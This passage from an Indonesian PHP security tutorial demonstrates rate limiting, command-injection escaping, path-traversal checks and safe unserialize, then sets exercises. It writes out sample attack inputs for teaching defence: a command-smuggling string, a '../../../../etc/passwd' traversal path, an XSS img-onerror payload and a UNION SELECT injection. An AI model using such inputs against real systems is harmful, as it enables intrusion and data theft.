foreach ([0, 5, 10, 15, 20] as $t) $hasil[] = $limiter->izinkan('192.0.2.1|ani@contoh.test', 1000 + $t) ? 'boleh' : 'TOLAK';
echo "Percobaan 0,5,10,15,20s: ", implode(' ', $hasil), "\n";
echo "Setelah 61 detik       : ", $limiter->izinkan('192.0.2.1|ani@contoh.test', 1000 + 81) ? 'boleh' : 'TOLAK', "\n";
echo "IP lain tidak terdampak: ", $limiter->izinkan('198.51.100.7|ani@contoh.test', 1020) ? 'boleh' : 'TOLAK', "\n";
```

Keluaran:

```
random_bytes(16) -> hex : 32 karakter
random_int(1, 6)        : ok
Token URL-safe          : 43 karakter
Token valid            : true
Percobaan 0,5,10,15,20s: boleh boleh boleh TOLAK TOLAK
Setelah 61 detik       : boleh
IP lain tidak terdampak: boleh
```

Perhatikan bahwa `random_bytes` dan `random_int` memakai sumber acak kriptografis sistem operasi, berbeda dengan `rand()`/`mt_rand()` yang dapat ditebak. Rate limiter di contoh hanya hidup selama skrip berjalan; di aplikasi nyata state-nya harus bersama antar request (Redis, database, atau cache framework).

### Command Injection dan Path Traversal

```php
<?php
// injeksi.php
declare(strict_types=1);

$input = 'contoh.test; echo DIEKSEKUSI';

echo "Tanpa escape (rentan): echo ping -c1 $input\n";
echo "Dengan escapeshellarg: echo ping -c1 ", escapeshellarg($input), "\n";

// Cara terbaik: jangan pakai shell; validasi dengan allowlist
function hostValid(string $h): bool
{
    return filter_var($h, FILTER_VALIDATE_DOMAIN, FILTER_FLAG_HOSTNAME) !== false;
}
var_dump(hostValid('contoh.test'), hostValid($input));

// Path traversal
$folder = sys_get_temp_dir() . '/php-keamanan-demo';
@mkdir($folder);
file_put_contents("$folder/publik.txt", 'boleh dibaca');

function bacaAman(string $folder, string $diminta): ?string
{
    $basis = realpath($folder);
    $nyata = realpath($basis . DIRECTORY_SEPARATOR . $diminta);
    if ($nyata === false || !str_starts_with($nyata, $basis . DIRECTORY_SEPARATOR)) return null;
    return file_get_contents($nyata);
}
var_dump(bacaAman($folder, 'publik.txt'));
var_dump(bacaAman($folder, '../../../../etc/passwd'));
var_dump(bacaAman($folder, 'tidak-ada.txt'));

// Deserialization: jangan unserialize data pengguna
$aman = unserialize('O:8:"stdClass":0:{}', ['allowed_classes' => false]);
echo get_class($aman), "\n";                    // __PHP_Incomplete_Class, bukan object sebenarnya

unlink("$folder/publik.txt");
rmdir($folder);
```

Keluaran:

```
Tanpa escape (rentan): echo ping -c1 contoh.test; echo DIEKSEKUSI
Dengan escapeshellarg: echo ping -c1 'contoh.test; echo DIEKSEKUSI'
bool(true)
bool(false)
string(12) "boleh dibaca"
NULL
NULL
__PHP_Incomplete_Class
```

## Latihan

1. Tulis kelas `Validator` yang menerima aturan seperti `['umur' => 'wajib|int|min:17|max:120', 'email' => 'wajib|email']` dan mengembalikan array error per field, termasuk pengecekan bahwa nilai bukan array. Tambahkan aturan `in:a,b,c` dan `regex:/.../`. Mengapa validasi di JavaScript saja tidak cukup?
2. Buat halaman buku tamu berbasis SQLite yang menyimpan komentar. Pertama tulis versi **rentan XSS** (komentar ditampilkan mentah) dan buktikan dengan komentar `<img src=x onerror=alert(1)>`. Perbaiki dengan `htmlspecialchars` dan tambahkan header `Content-Security-Policy`. Jelaskan perbedaan XSS *stored* dan *reflected*.
3. Ambil fungsi pencarian produk `cariProduk(string $q, string $urutkan, int $halaman)` yang ditulis dengan penyambungan string, dan buktikan injeksi dengan `' UNION SELECT ...` pada SQLite. Perbaiki dengan prepared statement, `LIKE` yang di-bind, allowlist untuk `$urutkan`, dan validasi `$halaman` sebagai integer positif.
4. Implementasikan alur registrasi dan login lengkap: password di-hash dengan `password_hash`, verifikasi dengan `password_verify`, `password_needs_rehash` untuk upgrade otomatis, `session_regenerate_id(true)`, token CSRF pada semua form POST, pesan error generik, dan rate limit 5 percobaan per 15 menit per kombinasi IP dan email. Jelaskan mengapa pesan "email tidak terdaftar" berbahaya.
5. Lakukan **audit keamanan mini** pada proyek `web-demo` dari [Modul 6](06-http-request-handling.md): periksa semua pemakaian `$_GET`, `$_POST`, dan `$_FILES`; cari output tanpa escaping; periksa pengaturan cookie dan session; tambahkan security headers lewat satu file `bootstrap.php`; dan tulis laporan satu halaman berisi temuan, tingkat risiko, dan perbaikannya sesuai kategori OWASP Top 10.

---

[← Modul 6: HTTP, Request Handling, Cookie & Session](06-http-request-handling.md) · [Daftar Isi](README.md#daftar-isi) · [Modul 8: Database: PDO, MySQLi, ORM & Migrations →](08-database.md)
